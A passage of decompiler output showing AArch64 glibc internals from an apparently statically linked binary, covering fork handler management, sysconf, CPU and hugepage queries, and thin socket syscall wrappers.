      *plVar20 = lVar13;
      *(long *)puVar9 = *plVar18;
      *(long **)(lVar13 + 8) = plVar20;
    }
  }
  bVar1 = *(byte *)(lVar10 + -0x30e);
  lVar13 = *(long *)(lVar10 + -0x660);
  plVar20 = *(long **)(lVar10 + -0x658);
  *(long **)(lVar13 + 8) = plVar20;
  *plVar20 = lVar13;
  *plVar18 = (long)plVar18;
  plVar18[1] = (long)plVar18;
  *plVar12 = (long)plVar12;
  plVar12[1] = (long)plVar12;
  if ((bVar1 & 1) == 0) {
    *(long **)(lVar10 + -0x660) = plVar18;
    *(long **)(lVar10 + -0x658) = plVar18;
    plVar18[1] = lVar10 + -0x660;
    DataMemoryBarrier(2,3);
    *plVar18 = lVar10 + -0x660;
  }
  else {
    *(long **)(lVar10 + -0x660) = plVar12;
    *(long **)(lVar10 + -0x658) = plVar12;
    plVar12[1] = lVar10 + -0x660;
    DataMemoryBarrier(2,3);
    *plVar12 = lVar10 + -0x660;
  }
  iVar7 = 0;
  __run_postfork_handlers(1,bVar5,uVar8);
LAB_0041336c:
  if (local_68 - *(long *)PTR___stack_chk_guard_0049fb78 == 0) {
    return iVar7;
  }
  __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                   local_68 - *(long *)PTR___stack_chk_guard_0049fb78);
}

// ---- __register_atfork @ 004135a0 ----
undefined8
__register_atfork(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  long lVar1;
  long lVar2;
  int iVar3;
  ulong uVar4;
  undefined8 *puVar5;
  
  iVar3 = __aarch64_cas4_acq(0,1,&atfork_lock);
  if (iVar3 != 0) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (fork_handler_counter == 0) {
    DAT_004a6880 = &DAT_004a6888;
    DAT_004a6878 = _UNK_00469b18;
    fork_handlers = 0;
LAB_00413604:
    puVar5 = (undefined8 *)(DAT_004a6880 + fork_handlers * 0x28);
LAB_00413618:
    lVar2 = fork_handler_counter;
    fork_handlers = fork_handlers + 1;
    if (puVar5 != (undefined8 *)0x0) {
      *puVar5 = param_1;
      puVar5[1] = param_2;
      puVar5[2] = param_3;
      puVar5[3] = param_4;
      lVar1 = lVar2 + 1;
      if (lVar2 != -1) {
        fork_handler_counter = lVar1;
        puVar5[4] = lVar1;
        iVar3 = __aarch64_swp4_rel(0,&atfork_lock);
        if (1 < iVar3) {
          __lll_lock_wake_private(&atfork_lock);
        }
        return 0;
      }
      __libc_fatal("fork handler counter overflow");
    }
  }
  else {
    if (DAT_004a6878 == -1) {
      iVar3 = __aarch64_swp4_rel(0,&atfork_lock);
      goto joined_r0x004136ac;
    }
    if (fork_handlers != DAT_004a6878) goto LAB_00413604;
    uVar4 = __libc_dynarray_emplace_enlarge(&fork_handlers,&DAT_004a6888,0x28);
    if ((uVar4 & 1) != 0) {
      puVar5 = (undefined8 *)(DAT_004a6880 + fork_handlers * 0x28);
      goto LAB_00413618;
    }
    if (DAT_004a6880 != &DAT_004a6888) {
      free(DAT_004a6880);
    }
    DAT_004a6880 = &DAT_004a6888;
    fork_handlers = _DAT_00469b20;
    DAT_004a6878 = _UNK_00469b28;
  }
  iVar3 = __aarch64_swp4_rel(0,&atfork_lock);
joined_r0x004136ac:
  if (1 < iVar3) {
    __lll_lock_wake_private(&atfork_lock);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 00413780 ----

void __unregister_atfork(long param_1)

{
  undefined8 *puVar1;
  bool bVar2;
  undefined8 *puVar3;
  undefined8 *puVar4;
  int iVar5;
  ulong uVar6;
  undefined8 *puVar7;
  long lVar8;
  long lVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  
  iVar5 = __aarch64_cas4_acq(0,1,&atfork_lock);
  if (iVar5 != 0) {
    __lll_lock_wait_private(&atfork_lock);
  }
  lVar9 = fork_handlers;
  if (fork_handlers != 0) {
    lVar8 = 0;
    puVar7 = DAT_004a6880;
    do {
      lVar8 = lVar8 + 1;
      if (param_1 == puVar7[3]) {
        puVar1 = DAT_004a6880 + fork_handlers * 5;
        puVar4 = puVar7;
        while (puVar3 = puVar4, puVar4 = puVar3 + 5, puVar4 != puVar1) {
          if (puVar3[8] != param_1) {
            uVar12 = *puVar4;
            uVar13 = puVar3[6];
            uVar11 = puVar3[8];
            uVar10 = puVar3[7];
            puVar7[4] = puVar3[9];
            *puVar7 = uVar12;
            puVar7[1] = uVar13;
            puVar7[3] = uVar11;
            puVar7[2] = uVar10;
            puVar7 = puVar7 + 5;
          }
        }
        if (puVar7 != puVar1) {
          bVar2 = false;
          uVar6 = 0;
          do {
            uVar6 = uVar6 + 1;
            if (lVar9 != 0) {
              lVar9 = lVar9 + -1;
              bVar2 = true;
            }
          } while (uVar6 < (ulong)(((long)puVar1 - (long)puVar7 >> 3) * -0x3333333333333333));
          if (bVar2) {
            fork_handlers = lVar9;
          }
        }
        break;
      }
      puVar7 = puVar7 + 5;
    } while (fork_handlers != lVar8);
  }
  iVar5 = __aarch64_swp4_rel(0,&atfork_lock);
  if (iVar5 < 2) {
    return;
  }
  __lll_lock_wake_private(&atfork_lock);
  return;
}

// ---- __run_prefork_handlers @ 004138e0 ----

undefined8 __run_prefork_handlers(uint param_1)

{
  ulong *puVar1;
  undefined8 uVar2;
  int iVar3;
  ulong uVar4;
  code *pcVar5;
  ulong uVar6;
  ulong uVar7;
  ulong uVar8;
  undefined8 *unaff_x24;
  ulong unaff_x25;
  
  if (((param_1 & 1) != 0) && (iVar3 = __aarch64_cas4_acq(0,1,&atfork_lock), iVar3 != 0)) {
    __lll_lock_wait_private(&atfork_lock);
  }
  uVar2 = fork_handler_counter;
  if (fork_handlers == 0) {
    return uVar2;
  }
  uVar7 = fork_handlers - 1;
  uVar4 = fork_handlers;
  uVar8 = fork_handlers;
  if (fork_handlers <= uVar7) goto LAB_004139d8;
  do {
    pcVar5 = *(code **)(DAT_004a6880 + uVar7 * 0x28);
    unaff_x24 = (undefined8 *)(DAT_004a6880 + uVar7 * 0x28);
    unaff_x25 = unaff_x24[4];
    if (pcVar5 != (code *)0x0) {
      if ((param_1 & 1) != 0) goto LAB_004139e0;
      (*pcVar5)();
      uVar4 = fork_handlers;
    }
LAB_00413968:
    puVar1 = (ulong *)(DAT_004a6880 + uVar8 * 0x28 + -0x30);
    do {
      uVar8 = uVar7;
      if (uVar8 == 0) {
        return uVar2;
      }
      if (uVar4 <= uVar8 - 1) {
        uVar4 = __libc_dynarray_at_failure();
        break;
      }
      uVar6 = *puVar1;
      puVar1 = puVar1 + -5;
      uVar7 = uVar8 - 1;
    } while (unaff_x25 <= uVar6);
    uVar7 = uVar8 - 1;
  } while (uVar7 < uVar4);
LAB_004139d8:
  __libc_dynarray_at_failure(uVar4,uVar7);
LAB_004139e0:
  iVar3 = __aarch64_swp4_rel(0,&atfork_lock);
  if (iVar3 < 2) {
    (*(code *)*unaff_x24)();
  }
  else {
    __lll_lock_wake_private(&atfork_lock);
    (*(code *)*unaff_x24)();
  }
  unaff_x24 = (undefined8 *)&atfork_lock;
  iVar3 = __aarch64_cas4_acq(0,1,&atfork_lock);
  uVar4 = fork_handlers;
  if (iVar3 != 0) {
    __lll_lock_wait_private(&atfork_lock);
    uVar4 = fork_handlers;
  }
  goto LAB_00413968;
}

// ---- __run_postfork_handlers @ 00413a4c ----

void __run_postfork_handlers(int param_1,uint param_2,ulong param_3)

{
  int iVar1;
  ulong *puVar2;
  ulong uVar3;
  undefined1 *puVar4;
  long lVar5;
  ulong uVar6;
  
  if (fork_handlers != 0) {
    uVar3 = 0;
LAB_00413a8c:
    lVar5 = uVar3 * 0x28;
    puVar4 = (undefined1 *)(DAT_004a6880 + uVar3 * 0x28);
    uVar6 = *(ulong *)(puVar4 + 0x20);
    if (uVar6 <= param_3) {
      if ((param_2 & 1) != 0) goto LAB_00413adc;
      if (param_1 == 1) {
        if (*(code **)(puVar4 + 0x10) != (code *)0x0) {
          (**(code **)(puVar4 + 0x10))();
          goto LAB_00413b8c;
        }
      }
      else if ((param_1 == 2) && (*(code **)(puVar4 + 8) != (code *)0x0)) {
        (**(code **)(puVar4 + 8))();
LAB_00413b8c:
        if (fork_handlers <= uVar3) goto LAB_00413b28;
        goto LAB_00413b9c;
      }
LAB_00413abc:
      uVar3 = uVar3 + 1;
      do {
        if (fork_handlers <= uVar3) break;
        if (uVar3 < fork_handlers) goto LAB_00413a8c;
        __libc_dynarray_at_failure(fork_handlers,uVar3);
LAB_00413adc:
        iVar1 = __aarch64_swp4_rel(0,&atfork_lock);
        if (1 < iVar1) {
          __lll_lock_wake_private(&atfork_lock);
        }
        if (param_1 == 1) {
          if (*(code **)(puVar4 + 0x10) != (code *)0x0) {
            (**(code **)(puVar4 + 0x10))();
          }
        }
        else if ((param_1 == 2) && (*(code **)(puVar4 + 8) != (code *)0x0)) {
          (**(code **)(puVar4 + 8))();
        }
        puVar4 = &atfork_lock;
        iVar1 = __aarch64_cas4_acq(0,1,&atfork_lock);
        if (iVar1 != 0) {
          __lll_lock_wait_private(&atfork_lock);
        }
        if (uVar3 < fork_handlers) {
LAB_00413b9c:
          lVar5 = DAT_004a6880 + lVar5;
          if (*(ulong *)(lVar5 + 0x20) == uVar6) goto LAB_00413abc;
        }
        else {
LAB_00413b28:
          if (fork_handlers == 0) break;
        }
        puVar2 = (ulong *)(DAT_004a6880 + 0x20);
        uVar3 = 0;
        while (*puVar2 <= uVar6) {
          uVar3 = uVar3 + 1;
          puVar2 = puVar2 + 5;
          if (fork_handlers <= uVar3) goto LAB_00413b64;
        }
      } while( true );
    }
  }
LAB_00413b64:
  if (((param_2 & 1) != 0) && (iVar1 = __aarch64_swp4_rel(0,&atfork_lock), 1 < iVar1)) {
    __lll_lock_wake_private(&atfork_lock);
    return;
  }
  return;
}

// ---- __libc_atfork_freemem @ 00413c30 ----
void __libc_atfork_freemem(void)

{
  int iVar1;
  
  iVar1 = __aarch64_cas4_acq(0,1,&atfork_lock);
  if (iVar1 != 0) {
    __lll_lock_wait_private(&atfork_lock);
  }
  if (DAT_004a6880 != &DAT_004a6888) {
    free(DAT_004a6880);
  }
  DAT_004a6880 = &DAT_004a6888;
  fork_handlers = _DAT_00469b10;
  DAT_004a6878 = _UNK_00469b18;
  iVar1 = __aarch64_swp4_rel(0,&atfork_lock);
  if (iVar1 < 2) {
    return;
  }
  __lll_lock_wake_private(&atfork_lock);
  return;
}

// ---- sysconf @ 00413dc0 ----
long sysconf(int __name)

{
  undefined8 uVar1;
  int iVar2;
  char *pcVar3;
  long lVar4;
  ulong uVar5;
  undefined *puVar6;
  long lVar7;
  rlimit local_78;
  char acStack_68 [32];
  long local_48;
  
  local_48 = *(long *)PTR___stack_chk_guard_0049fb78;
  if (__name == 0xbb) {
    uVar1 = ctr_el0;
    pcVar3 = (char *)(long)(4 << (ulong)((uint)uVar1 & 0xf));
    goto switchD_004140e0_default;
  }
  if (__name == 0xbe) {
    uVar1 = ctr_el0;
    pcVar3 = (char *)(long)(4 << (ulong)((uint)uVar1 >> 0x10 & 0xf));
    goto switchD_004140e0_default;
  }
  pcVar3 = PTR___stack_chk_guard_0049fb78;
  if (0x8b < __name) {
    if (__name == 0xf9) {
      pcVar3 = *(char **)PTR__dl_minsigstacksize_0049fe98;
      if (*(char **)PTR__dl_minsigstacksize_0049fe98 == (char *)0x0) {
        lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
        pcVar3 = PTR___stack_chk_guard_0049fb78;
        puVar6 = (undefined *)0x0;
        if (lVar7 == 0) {
          __libc_assert_fail("GLRO(dl_minsigstacksize) != 0","../sysdeps/unix/sysv/linux/sysconf.c",
                             0x57,"linux_sysconf");
        }
        goto LAB_00414468;
      }
    }
    else if (__name == 0xfa) {
      lVar7 = *(long *)PTR__dl_minsigstacksize_0049fe98;
      if (lVar7 == 0) {
        lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
        puVar6 = (undefined *)0x0;
        if (lVar7 == 0) {
          __libc_assert_fail("minsigstacksize != 0","../sysdeps/unix/sysv/linux/sysconf-sigstksz.h",
                             0x19,"sysconf_sigstksz");
        }
        goto LAB_00414468;
      }
      pcVar3 = (char *)(lVar7 << 2);
      if (lVar7 < 0x1400) {
        pcVar3 = (char *)0x5000;
      }
    }
    else {
      if (__name != 0x95) {
        if (0xb2 < __name) {
          switch(__name) {
          case 0xb3:
          case 0xb5:
          case 0xb6:
          case 0xb7:
          case 0xb8:
          case 0xed:
          case 0xee:
          case 0xf0:
          case 0xf2:
          case 0xf3:
          case 0xf4:
          case 0xf5:
          case 0xf6:
            goto code_r0x0041400c;
          case 0xb4:
code_r0x00414190:
            pcVar3 = (char *)0x40;
            break;
          case 0xb9:
          case 0xba:
          case 0xbb:
          case 0xbc:
          case 0xbd:
          case 0xbe:
          case 0xbf:
          case 0xc0:
          case 0xc1:
          case 0xc2:
          case 0xc3:
          case 0xc4:
          case 0xc5:
          case 0xc6:
          case 199:
code_r0x00414184:
            pcVar3 = (char *)0x0;
            break;
          default:
            goto code_r0x00413ff4;
          case 0xeb:
          case 0xec:
            goto code_r0x00413ed4;
          case 0xef:
code_r0x00414218:
            pcVar3 = (char *)0x1;
          }
          goto switchD_004140e0_default;
        }
LAB_004141c4:
        uVar5 = 1L << ((ulong)(__name - 0x7d) & 0x3f);
        if ((uVar5 & 0x1fff7a8fffee0b) != 0) goto code_r0x0041400c;
        if ((uVar5 & 0x8430001180) == 0) {
          if ((uVar5 & 0x20000140000074) == 0) goto code_r0x00413ff4;
          goto code_r0x00414218;
        }
      }
code_r0x00413ed4:
      pcVar3 = (char *)0x31069;
    }
    goto switchD_004140e0_default;
  }
  if (0x89 < __name) goto code_r0x00413ed4;
  if (__name == 3) {
    iVar2 = __open64_nocancel("/proc/sys/kernel/ngroups_max",0x80000);
    if (iVar2 == -1) {
code_r0x00414090:
      pcVar3 = (char *)0x10000;
    }
    else {
LAB_00413f5c:
      lVar7 = tpidr_el0;
      do {
        lVar4 = __read_nocancel(iVar2,acStack_68,0x1f);
        if (lVar4 != -1) {
          __close_nocancel(iVar2);
          if (lVar4 < 1) goto LAB_00413fe8;
          acStack_68[lVar4] = '\0';
          pcVar3 = (char *)__isoc23_strtoll(acStack_68,&local_78,10);
          if (((char *)local_78.rlim_cur == acStack_68) ||
             (*(char *)local_78.rlim_cur != '\0' && *(char *)local_78.rlim_cur != '\n'))
          goto LAB_00413fe8;
          goto switchD_004140e0_default;
        }
      } while (*(int *)(lVar7 + 0x28) == 4);
      __close_nocancel(iVar2);
LAB_00413fe8:
      switch(__name) {
      case 0:
      case 6:
      case 0x17:
      case 0x18:
      case 0x1b:
      case 0x20:
      case 0x22:
      case 0x23:
        goto code_r0x0041400c;
      case 1:
        lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
        puVar6 = (undefined *)0x0;
        pcVar3 = PTR___stack_chk_guard_0049fb78;
        if (lVar7 == 0) {
          lVar7 = __get_child_max(PTR___stack_chk_guard_0049fb78,0,0);
          return lVar7;
        }
        goto LAB_00414468;
      case 2:
        iVar2 = __getclktck();
        pcVar3 = (char *)(long)iVar2;
        break;
      case 3:
        goto code_r0x00414090;
      case 4:
        iVar2 = getdtablesize();
        pcVar3 = (char *)(long)iVar2;
        break;
      case 5:
code_r0x0041419c:
        pcVar3 = (char *)0x10;
        break;
      case 7:
      case 8:
        goto code_r0x00414218;
      case 9:
      case 10:
      case 0xb:
      case 0xc:
      case 0xd:
      case 0xe:
      case 0xf:
      case 0x10:
      case 0x11:
      case 0x12:
      case 0x13:
      case 0x14:
      case 0x15:
      case 0x16:
      case 0x1d:
        goto code_r0x00413ed4;
      case 0x19:
code_r0x00414148:
        pcVar3 = (char *)0x14;
        break;
      case 0x1a:
      case 0x21:
code_r0x004140e8:
        pcVar3 = (char *)0x7fffffff;
        break;
      case 0x1c:
        pcVar3 = (char *)0x8000;
        break;
      case 0x1e:
        iVar2 = getpagesize();
        pcVar3 = (char *)(long)iVar2;
        break;
      case 0x1f:
      case 0x2a:
code_r0x0041416c:
        pcVar3 = (char *)0x20;
        break;
      case 0x24:
      case 0x26:
        pcVar3 = (char *)0x63;
        break;
      case 0x25:
      case 0x2b:
      case 0x2d:
code_r0x00414118:
        pcVar3 = (char *)0x800;
        break;
      case 0x27:
        pcVar3 = (char *)0x3e8;
        break;
      case 0x28:
code_r0x004140f4:
        pcVar3 = (char *)0xff;
        break;
      default:
        goto code_r0x00413ff4;
      case 0x2c:
code_r0x00414100:
        pcVar3 = (char *)0x7fff;
      }
    }
    goto switchD_004140e0_default;
  }
  if (__name == 0x22) {
    iVar2 = getrlimit64(__RLIMIT_SIGPENDING,&local_78);
    pcVar3 = (char *)local_78.rlim_cur;
    if (iVar2 != 0) {
      iVar2 = __open64_nocancel("/proc/sys/kernel/rtsig-max",0x80000);
      if (iVar2 != -1) goto LAB_00413f5c;
      pcVar3 = (char *)0xffffffffffffffff;
    }
    goto switchD_004140e0_default;
  }
  if (__name == 0) {
    iVar2 = getrlimit64(RLIMIT_STACK,&local_78);
    pcVar3 = (char *)0x20000;
    if (((iVar2 == 0) && ((char *)0x7ffff < local_78.rlim_cur)) &&
       (pcVar3 = (char *)(local_78.rlim_cur >> 2), (char *)0x600000 < pcVar3)) {
      pcVar3 = (char *)0x600000;
    }
    goto switchD_004140e0_default;
  }
  if (0x5a < __name) {
    if (0x7c < __name) goto LAB_004141c4;
    if (__name < 0x65) {
      uVar5 = 1L << ((ulong)(__name - 0x5b) & 0x3f);
      if ((uVar5 & 0x38d) != 0) goto code_r0x00414218;
      if ((uVar5 & 0x30) != 0) goto code_r0x00413ed4;
      if ((uVar5 & 0x42) == 0) goto code_r0x00413ff4;
      pcVar3 = (char *)0xffffffffffffffff;
    }
    else {
      pcVar3 = (char *)0x8;
      switch(__name) {
      case 0x66:
      case 0x73:
        goto code_r0x004140f4;
      case 0x67:
        goto code_r0x00414184;
      case 0x68:
      case 0x79:
      case 0x7a:
      case 0x7b:
      case 0x7c:
        goto code_r0x004140e8;
      case 0x69:
        pcVar3 = (char *)0xffffffff80000000;
        break;
      case 0x6a:
        goto code_r0x00414190;
      case 0x6b:
        goto code_r0x0041416c;
      case 0x6c:
        goto code_r0x0041419c;
      case 0x6d:
        goto code_r0x00414148;
      case 0x6e:
      case 0x71:
        goto code_r0x00414100;
      case 0x6f:
        pcVar3 = (char *)0x7f;
        break;
      case 0x70:
        pcVar3 = (char *)0xffffffffffffff80;
        break;
      case 0x72:
        pcVar3 = (char *)0xffffffffffff8000;
        break;
      case 0x74:
        pcVar3 = (char *)0xffffffff;
        break;
      case 0x75:
        goto code_r0x0041400c;
      case 0x76:
        pcVar3 = (char *)0xffff;
        break;
      case 0x77:
        pcVar3 = (char *)0x1000;
        break;
      case 0x78:
        goto code_r0x00414118;
      }
    }
    goto switchD_004140e0_default;
  }
  if (__name < 0x47) {
    if (__name < 0x2e) {
      if (-1 < __name) goto LAB_00413fe8;
    }
    else {
      uVar5 = 1L << ((ulong)(__name - 0x2e) & 0x3f);
      if ((uVar5 & 0x1fbf98) != 0) goto code_r0x0041400c;
      if ((uVar5 & 0x600067) != 0) goto code_r0x00413ed4;
      pcVar3 = (char *)0x400;
      if ((uVar5 & 0x1804000) != 0) goto switchD_004140e0_default;
    }
code_r0x00413ff4:
    lVar7 = tpidr_el0;
    *(undefined4 *)(lVar7 + 0x28) = 0x16;
code_r0x0041400c:
    pcVar3 = (char *)0xffffffffffffffff;
    goto switchD_004140e0_default;
  }
  switch(__name) {
  case 0x48:
    goto code_r0x0041416c;
  case 0x49:
  case 0x5a:
    pcVar3 = (char *)0x4;
    break;
  case 0x4a:
    pcVar3 = (char *)0x400;
    break;
  case 0x4b:
    pcVar3 = *(char **)PTR__dl_minsigstacksize_0049fe98;
    if (pcVar3 == (char *)0x0) {
      lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
      pcVar3 = PTR___stack_chk_guard_0049fb78;
      puVar6 = (undefined *)0x0;
      if (lVar7 == 0) {
        __libc_assert_fail("pthread_stack_min != 0",
                           "../sysdeps/unix/sysv/linux/sysconf-pthread_stack_min.h",0x1a,
                           "__get_pthread_stack_min");
      }
      goto LAB_00414468;
    }
    if ((long)pcVar3 < 0x20000) {
      pcVar3 = (char *)0x20000;
    }
    break;
  case 0x4c:
    goto code_r0x0041400c;
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
    goto code_r0x00413ed4;
  case 0x53:
    iVar2 = get_nprocs_conf();
    pcVar3 = (char *)(long)iVar2;
    break;
  case 0x54:
    iVar2 = get_nprocs();
    pcVar3 = (char *)(long)iVar2;
    break;
  case 0x55:
    lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
    puVar6 = (undefined *)0x0;
    if (lVar7 == 0) {
      lVar7 = get_phys_pages();
      return lVar7;
    }
    goto LAB_00414468;
  case 0x56:
    lVar7 = local_48 - *(long *)PTR___stack_chk_guard_0049fb78;
    puVar6 = (undefined *)0x0;
    if (lVar7 == 0) {
      lVar7 = get_avphys_pages();
      return lVar7;
    }
    goto LAB_00414468;
  case 0x57:
    goto code_r0x004140e8;
  case 0x58:
    pcVar3 = (char *)0x2000;
    break;
  case 0x59:
    pcVar3 = (char *)0x2bc;
    break;
  default:
    pcVar3 = (char *)0x100;
  }
switchD_004140e0_default:
  lVar7 = 0;
  puVar6 = PTR___stack_chk_guard_0049fb78;
  if (local_48 == *(long *)PTR___stack_chk_guard_0049fb78) {
    return (long)pcVar3;
  }
LAB_00414468:
  __stack_chk_fail(pcVar3,puVar6,lVar7);
}

// ---- get_nproc_stat @ 00415110 ----

int get_nproc_stat(void)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  long *local_458;
  long *plStack_450;
  undefined1 auStack_448 [1024];
  long local_48;
  
  iVar3 = 0;
  local_48 = *(long *)PTR___stack_chk_guard_0049fb78;
  local_458 = &local_48;
  plStack_450 = &local_48;
  iVar1 = __open64_nocancel("/proc/stat",0x80000,PTR___stack_chk_guard_0049fb78,0);
  if (iVar1 != -1) {
    iVar3 = 0;
    while ((((pcVar2 = (char *)next_line(iVar1,auStack_448,&local_458,&plStack_450,&local_48),
             pcVar2 != (char *)0x0 && (*pcVar2 == 'c')) && (pcVar2[1] == 'p')) && (pcVar2[2] == 'u')
           )) {
      if ((byte)pcVar2[3] - 0x30 < 10) {
        iVar3 = iVar3 + 1;
      }
    }
    __close_nocancel(iVar1);
  }
  if (local_48 - *(long *)PTR___stack_chk_guard_0049fb78 != 0) {
    __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                     local_48 - *(long *)PTR___stack_chk_guard_0049fb78);
  }
  return iVar3;
}

// ---- __malloc_hugepage_config @ 00415e84 ----

void __malloc_hugepage_config(ulong param_1,ulong *param_2,uint *param_3)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  byte *pbVar5;
  char *pcVar6;
  byte bVar7;
  long lVar8;
  long lVar9;
  uint uVar10;
  ulong uVar11;
  char *pcVar12;
  char acStack_468 [1024];
  long local_68;
  
  local_68 = *(long *)PTR___stack_chk_guard_0049fb78;
  *param_2 = 0;
  *param_3 = 0;
  if (param_1 == 0) {
    pcVar12 = (char *)0x0;
    iVar2 = __open64_nocancel("/proc/meminfo",0);
    if (iVar2 != -1) {
      lVar4 = __pread64_nocancel(iVar2,acStack_468,0x1ff,0);
      while (-1 < lVar4) {
        acStack_468[lVar4] = '\0';
        pcVar6 = strstr(acStack_468,"Hugepagesize:");
        if (pcVar6 != (char *)0x0) {
          bVar7 = pcVar6[0xe];
          uVar10 = bVar7 - 0x30;
          pbVar5 = (byte *)(pcVar6 + 0xf);
          lVar4 = 0;
          if (bVar7 == 0x20 || (uVar10 & 0xff) < 10) goto LAB_004160d4;
          break;
        }
        pcVar6 = rindex(acStack_468,10);
        if (pcVar6 == (char *)0x0) break;
        pcVar12 = pcVar6 + (long)(pcVar12 + (1 - (long)acStack_468));
        lVar4 = __pread64_nocancel(iVar2,acStack_468,0x1ff,pcVar12);
      }
      __close_nocancel(iVar2);
    }
    *param_2 = 0;
  }
  else {
    iVar2 = __open64_nocancel("/sys/kernel/mm/hugepages",0x4000,0);
    if (iVar2 != -1) {
      while (lVar4 = getdents64(iVar2,acStack_468,0x400), 1 < lVar4 + 1U) {
        pcVar12 = acStack_468;
        do {
          pcVar6 = pcVar12 + *(ushort *)(pcVar12 + 0x10);
          if (((pcVar12[0x13] != '.') &&
              (iVar3 = strncmp(pcVar12 + 0x13,"hugepages-",10), iVar3 == 0)) &&
             (uVar10 = (byte)pcVar12[0x1d] - 0x30, (uVar10 & 0xff) < 10)) {
            lVar9 = 0;
            pbVar5 = (byte *)(pcVar12 + 0x1e);
            do {
              lVar8 = (long)(int)uVar10;
              uVar10 = *pbVar5 - 0x30;
              lVar9 = lVar8 + lVar9 * 10;
              pbVar5 = pbVar5 + 1;
            } while ((uVar10 & 0xff) < 10);
            if (param_1 == lVar9 * 0x400) {
              uVar11 = (param_1 & 0xaaaaaaaaaaaaaaaa) >> 1 | (param_1 & 0x5555555555555555) << 1;
              uVar11 = (uVar11 & 0xcccccccccccccccc) >> 2 | (uVar11 & 0x3333333333333333) << 2;
              uVar11 = (uVar11 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar11 & 0xf0f0f0f0f0f0f0f) << 4;
              uVar11 = (uVar11 & 0xff00ff00ff00ff00) >> 8 | (uVar11 & 0xff00ff00ff00ff) << 8;
              uVar11 = (uVar11 & 0xffff0000ffff0000) >> 0x10 | (uVar11 & 0xffff0000ffff) << 0x10;
              *param_2 = param_1;
              *param_3 = (int)LZCOUNT(uVar11 >> 0x20 | uVar11 << 0x20) << 0x1a | 0x40000;
              goto LAB_00415fc0;
            }
          }
          pcVar12 = pcVar6;
        } while (pcVar6 != acStack_468 + lVar4);
      }
LAB_00415fc0:
      __close_nocancel(iVar2);
    }
  }
LAB_00415fd4:
  if (local_68 - *(long *)PTR___stack_chk_guard_0049fb78 != 0) {
    __stack_chk_fail(PTR___stack_chk_guard_0049fb78,0,
                     local_68 - *(long *)PTR___stack_chk_guard_0049fb78);
  }
  return;
LAB_004160d4:
  do {
    bVar1 = bVar7 == 0x20;
    bVar7 = *pbVar5;
    lVar9 = (long)(int)uVar10;
    uVar10 = bVar7 - 0x30;
    lVar9 = lVar9 + lVar4 * 10;
    if (bVar1) {
      lVar9 = lVar4;
    }
    pbVar5 = pbVar5 + 1;
    lVar4 = lVar9;
  } while (bVar7 == 0x20 || (uVar10 & 0xff) < 10);
  uVar11 = lVar9 << 10;
  __close_nocancel(iVar2);
  *param_2 = uVar11;
  if (uVar11 != 0) {
    uVar11 = (uVar11 & 0xaaaaaaaaaaaaaaaa) >> 1 | (uVar11 & 0x5555555555555555) << 1;
    uVar11 = (uVar11 & 0xcccccccccccccccc) >> 2 | (uVar11 & 0x3333333333333333) << 2;
    uVar11 = (uVar11 & 0xf0f0f0f0f0f0f0f0) >> 4 | (uVar11 & 0xf0f0f0f0f0f0f0f) << 4;
    uVar11 = (uVar11 & 0xff00ff00ff00ff00) >> 8 | (uVar11 & 0xff00ff00ff00ff) << 8;
    uVar11 = (uVar11 & 0xffff0000ffff0000) >> 0x10 | (uVar11 & 0xffff0000ffff) << 0x10;
    *param_3 = (int)LZCOUNT(uVar11 >> 0x20 | uVar11 << 0x20) << 0x1a | 0x40000;
  }
  goto LAB_00415fd4;
}

// ---- connect @ 004161e0 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = __syscall_cancel((long)__fd,__addr,__len,0,0,0,0xcb);
  return iVar1;
}

// ---- recvfrom @ 00416300 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel((long)__fd,__buf,__n,(long)__flags,__addr,__addr_len,0xcf);
  return sVar1;
}

// ---- sendto @ 00416340 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel((long)__fd,__buf,__n,(long)__flags,__addr,__addr_len,0xce);
  return sVar1;
}

// ---- socket @ 004163c0 ----

int socket(int __domain,int __type,int __protocol)

{
  long lVar1;
  
  CallSupervisor(0);
  if ((uint)__domain < 0xfffff001) {
    return __domain;
  }
  lVar1 = tpidr_el0;
  *(int *)(lVar1 + 0x28) = -__domain;
  return -1;
}

// ---- expand_dynamic_string_token @ 004177ec ----

void expand_dynamic_string_token(long param_1,char *param_2)

{
  long lVar1;
  long lVar2;
  ulong uVar3;
  void *pvVar4;
  long lVar5;
  ulong uVar6;
  
  lVar1 = _dl_dst_count(param_2);
  if (lVar1 == 0) {
    strdup(param_2);
    return;
  }
  lVar2 = thunk_FUN_00400290(param_2);
  lVar5 = *(long *)(param_1 + 0x390);
  if (lVar5 == 0) {
    if (**(char **)(param_1 + 8) != '\0') {
      __libc_assert_fail("(l)->l_name[0] == \'\\0\' || is_rtld_link_map (l)","dl-load.c",0x188,
                         "expand_dynamic_string_token");
    }
    lVar5 = _dl_get_origin();
    *(long *)(param_1 + 0x390) = lVar5;
    if (0xfffffffffffffffd < lVar5 - 1U) goto LAB_004178c8;
  }
  else if (lVar5 == -1) {
LAB_004178c8:
    uVar3 = 0;
    goto LAB_00417854;
  }
  uVar3 = thunk_FUN_00400290(lVar5);
LAB_00417854:
  uVar6 = *(ulong *)PTR__dl_platformlen_0049fbf0;
  if (uVar6 < 0x15) {
    uVar6 = 0x15;
  }
  if (uVar6 < uVar3) {
    uVar6 = uVar3;
  }
